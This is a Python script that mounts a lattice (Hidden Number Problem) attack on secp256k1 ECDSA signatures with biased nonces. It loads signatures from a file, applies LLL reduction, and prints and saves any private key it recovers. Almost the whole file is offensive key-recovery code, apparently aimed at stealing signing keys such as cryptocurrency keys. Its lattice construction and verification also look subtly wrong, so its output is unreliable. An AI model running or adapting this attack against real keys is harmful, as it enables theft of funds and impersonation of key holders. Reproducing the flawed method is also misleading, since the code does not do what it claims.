#!/usr/bin/env python3
"""
LATTICE ATTACK - HIDDEN NUMBER PROBLEM (HNP)
Attempts to recover private key from ECDSA signatures with biased nonces
Uses LLL lattice reduction algorithm
"""

import json
import sys

try:
    from fpylll import LLL, IntegerMatrix, CVP
    FPYLLL_AVAILABLE = True
except ImportError:
    FPYLLL_AVAILABLE = False
    print("⚠️  WARNING: fpylll not installed")
    print("   Install with: pip install fpylll")
    print("   (Requires system libraries: libfplll-dev)")

SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
SECP256K1_P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
SECP256K1_G = (
    0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
    0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
)

def mod_inverse(a, m):
    """Modular inverse"""
    return pow(a, -1, m)

def analyze_nonce_bias(signatures, num_samples=50):
    """
    Analyze nonces for bias by attempting to recover private key
    Uses Hidden Number Problem (HNP) formulation
    """
    print("=" * 80)
    print("LATTICE ATTACK - HIDDEN NUMBER PROBLEM")
    print("=" * 80)

    if not FPYLLL_AVAILABLE:
        print("\n❌ Cannot proceed without fpylll library")
        print("\nTo install fpylll:")
        print("  Ubuntu/Debian: sudo apt-get install libfplll-dev libmpfr-dev")
        print("  macOS: brew install fplll mpfr")
        print("  Then: pip install fpylll")
        return None

    # Use subset of signatures
    sigs_to_use = signatures[:num_samples]
    n_sigs = len(sigs_to_use)

    print(f"\nUsing {n_sigs} signatures for lattice construction")
    print(f"Curve order n: {hex(SECP256K1_N)}")
    print()

    # Extract values
    r_values = []
    s_values = []
    z_values = []

    for sig in sigs_to_use:
        r = int(sig['r'], 16)
        s = int(sig['s'], 16)
        z = int(sig['z'], 16)

        r_values.append(r)
        s_values.append(s)
        z_values.append(z)

    # Calculate t = (s^-1 * z) mod n for each signature
    # In ECDSA: k = s^-1 * (z + r*d) mod n
    # So: s^-1 * z = k - s^-1 * r * d mod n
    t_values = [(mod_inverse(s, SECP256K1_N) * z) % SECP256K1_N for s, z in zip(s_values, z_values)]
    u_values = [(mod_inverse(s, SECP256K1_N) * r) % SECP256K1_N for s, r in zip(s_values, r_values)]

    print("Constructing lattice matrix...")
    print(f"Dimensions: {n_sigs + 2} x {n_sigs + 2}")

    # Build lattice for HNP
    # We're looking for small k values (nonce bias)
    dimension = n_sigs + 2
    lattice = IntegerMatrix(dimension, dimension)

    # First row: n, 0, 0, ..., 0
    lattice[0, 0] = SECP256K1_N
    for j in range(1, dimension):
        lattice[0, j] = 0

    # Middle rows: u_i, 1, 0, ..., 0 (identity)
    for i in range(n_sigs):
        lattice[i + 1, 0] = u_values[i]
        for j in range(1, dimension):
            if j == i + 1:
                lattice[i + 1, j] = 1
            else:
                lattice[i + 1, j] = 0

    # Last row: t values
    lattice[dimension - 1, 0] = 0
    for i in range(n_sigs):
        lattice[dimension - 1, i + 1] = t_values[i]
    lattice[dimension - 1, dimension - 1] = 1

    print("Running LLL reduction (this may take a while)...")
    lll = LLL.reduction(lattice)

    print("✓ LLL reduction complete")
    print("\nAnalyzing reduced basis...")

    # Check if we found a short vector
    # The first vector should be the shortest
    first_vector = [lattice[0, j] for j in range(dimension)]

    print(f"\nFirst basis vector length: {sum(x**2 for x in first_vector)**0.5:.2f}")

    # Try to extract private key
    # If successful, first component should be close to private key
    potential_key = abs(first_vector[0])

    # Test if this is the private key
    print(f"\nPotential private key: {hex(potential_key)}")

    # Verify by checking if it works for our signatures
    print("\nVerifying against signatures...")

    matches = 0
    for i in range(min(10, n_sigs)):
        # Check if: s*k = z + r*d (mod n)
        r = r_values[i]
        s = s_values[i]
        z = z_values[i]

        # Calculate k from signature assuming this is the right key
        k = (mod_inverse(r, SECP256K1_N) * (s * potential_key - z)) % SECP256K1_N

        # Verify: does s = k^-1(z + r*d) mod n?
        expected_s = (mod_inverse(k, SECP256K1_N) * (z + r * potential_key)) % SECP256K1_N

        if expected_s == s:
            matches += 1

    print(f"Matches: {matches}/{min(10, n_sigs)}")

    if matches >= 8:  # At least 80% match
        print("\n" + "🎯" * 40)
        print("PRIVATE KEY RECOVERED!")
        print("🎯" * 40)
        print(f"\nPrivate key: {hex(potential_key)}")
        return potential_key
    else:
        print("\n✗ Lattice attack failed")
        print("  Possible reasons:")
        print("  - Nonces are properly random (no bias)")
        print("  - Need more signatures")
        print("  - Different lattice construction needed")
        return None

# Load signatures with z-values
print("Loading signatures with z-values...")
with open('signatures_with_z_values.json', 'r') as f:
    data = json.load(f)

signatures = data['signatures']
print(f"✓ Loaded {len(signatures)} signatures\n")

# Run lattice attack with different sample sizes
for num_samples in [30, 50, 100]:
    if num_samples > len(signatures):
        break

    print(f"\n{'=' * 80}")
    print(f"ATTEMPT WITH {num_samples} SIGNATURES")
    print(f"{'=' * 80}\n")

    result = analyze_nonce_bias(signatures, num_samples=num_samples)

    if result:
        # Save the recovered key
        with open('RECOVERED_PRIVATE_KEY.txt', 'w') as f:
            f.write(f"Private Key: {hex(result)}\n")
            f.write(f"Decimal: {result}\n")
        print(f"\n✓ Saved to: RECOVERED_PRIVATE_KEY.txt")
        break
    else:
        print(f"\nAttempt with {num_samples} signatures failed, trying more...")

print("\n" + "=" * 80)
print("LATTICE ATTACK COMPLETE")
print("=" * 80)
